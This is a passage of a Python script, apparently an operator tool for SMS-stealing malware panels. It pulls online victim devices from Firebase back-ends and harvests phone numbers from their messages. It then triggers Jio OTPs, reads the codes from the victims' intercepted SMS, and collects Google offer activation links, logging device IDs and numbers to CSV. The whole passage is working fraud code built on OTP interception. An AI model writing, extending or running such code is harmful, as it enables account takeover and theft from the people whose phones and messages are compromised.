            return "already_active", ""
        url = activation_url(str(google_data.get("redirectionURL", "")))
        if not url:
            return "no_activation_url", ""
        try:
            session.get(SUBMIT_URL, headers=offer_headers, timeout=20)
        except requests.RequestException:
            pass
        return "activation_url_found", url
    except requests.RequestException:
        return "activation_api_failed", ""

def save_link(url: str) -> None:
    """Save activation link to file"""
    if not url:
        return
    existing = set(LINKS_FILE.read_text(encoding="utf-8").splitlines()) if LINKS_FILE.exists() else set()
    if url in existing:
        return
    with LINKS_FILE.open("a", encoding="utf-8") as handle:
        handle.write(url + "\n")

def save_result(serial: int, device_id: str, mobile: str, status: str, url: str) -> None:
    """Save result to CSV with Nepal time"""
    nepal_date, nepal_time = get_nepal_time()
    
    exists = RESULTS_FILE.exists() and RESULTS_FILE.stat().st_size > 0
    with RESULTS_FILE.open("a", newline="", encoding="utf-8") as handle:
        writer = csv.DictWriter(handle, fieldnames=RESULT_FIELDS)
        if not exists:
            writer.writeheader()
        writer.writerow({
            "serial_number": serial,
            "device_id": device_id,
            "mobile_number": mobile,
            "status": status,
            "activation_url": url,
            "nepal_date": nepal_date,
            "nepal_time": nepal_time,
        })

def main() -> int:
    print("=" * 70)
    print("STEP 1: Validating and checking panels...")
    print("=" * 70)
    
    valid_panels = validate_panels()
    print(f"Valid panels: {len(valid_panels)} out of {len(FIREBASE_PANELS)}")
    
    all_online_devices: dict[str, dict[str, Any]] = {}
    device_messages: dict[str, dict[str, dict[str, Any]]] = {}
    
    for panel_idx, (base_url, firebase_key) in enumerate(valid_panels, start=1):
        print(f"\nPanel {panel_idx}: {base_url}")
        firebase = firebase_session()
        try:
            clients = firebase_get(firebase, base_url, firebase_key, "clients")
            if not isinstance(clients, dict):
                print(" → No clients found")
                continue
            online_count = 0
            for device_id, data in clients.items():
                if isinstance(data, dict) and data.get("status") is True:
                    all_online_devices[device_id] = {
                        "base_url": base_url,
                        "firebase_key": firebase_key,
                        "firebase_session": firebase,
                        "data": data,
                    }
                    online_count += 1
            print(f" → Online devices: {online_count}")
        except Exception as e:
            print(f" → Error: {e}")
    
    print(f"\nTotal Online Devices from all panels: {len(all_online_devices)}")
    if not all_online_devices:
        print("Koi online device nahi mila.")
        return 1
    
    print("\n" + "=" * 70)
    print("STEP 2: Scanning messages and collecting UNIQUE numbers...")
    print("=" * 70)
    
    mappings: dict[str, set[str]] = defaultdict(set)
    for i, (device_id, info) in enumerate(all_online_devices.items(), start=1):
        try:
            messages = latest_messages(
                info["firebase_session"],
                info["base_url"],
                info["firebase_key"],
                device_id,
                MESSAGE_SCAN_LIMIT,
            )
            device_messages[device_id] = messages
            for mobile in number_candidates(messages):
                mappings[mobile].add(device_id)
        except Exception as e:
            print(f"Error scanning {device_id}: {e}")
            device_messages[device_id] = {}
        if i % 15 == 0 or i == len(all_online_devices):
            print(f"Scanned: {i}/{len(all_online_devices)}")
    
    targets: list[tuple[str, str]] = []
    for mobile, devices in sorted(mappings.items()):
        if devices:
            targets.append((sorted(devices)[0], mobile))
    
    print(f"\nTotal Unique Number Candidates: {len(targets)}")
    if not targets:
        print("Koi number nahi mila.")
        return 1
    
    print("\n" + "=" * 70)
    print("STEP 3: Starting OTP + Activation on all unique numbers...")
    print("=" * 70)
    
    statuses: Counter[str] = Counter()
    for serial, (device_id, mobile) in enumerate(targets, start=1):
        info = all_online_devices.get(device_id)
        if not info:
            continue
        
        print(f"\n[{serial}/{len(targets)}] Device: {device_id} | ending: {mobile[-4:]}")
        base_url = info["base_url"]
        firebase_key = info["firebase_key"]
        firebase = info["firebase_session"]
        device = info["data"]
        
        if not isinstance(device, dict) or device.get("status") is not True:
            status, url = "device_offline", ""
        else:
            jio = jio_session()
            if not is_jio_number(jio, mobile):
                status, url = "not_jio_number", ""
            else:
                known_keys = set(device_messages.get(device_id, {}))
                if not send_otp(jio, mobile):
                    status, url = "otp_send_failed", ""
                elif not wait_for_otp(firebase, base_url, firebase_key, device_id, known_keys, jio, mobile):
                    status, url = "otp_failed", ""
                else:
                    status, url = get_activation(jio)
        
        statuses[status] += 1
        save_link(url)
        save_result(serial, device_id, mobile, status, url)
        print(f"Status: {status}")
        if url:
            print(f"LINK → {url}")
    
    print("\n" + "=" * 70)
    print("FINAL SUMMARY")
    print("=" * 70)
    print(f"Total Online Devices : {len(all_online_devices)}")
    print(f"Unique Numbers : {len(targets)}")
    for status, count in sorted(statuses.items()):
        print(f"{status:25}: {count}")
    print(f"\nLinks file : {LINKS_FILE.resolve()}")
    print(f"Results file : {RESULTS_FILE.resolve()}")
    return 0

if __name__ == "__main__":
    raise SystemExit(main())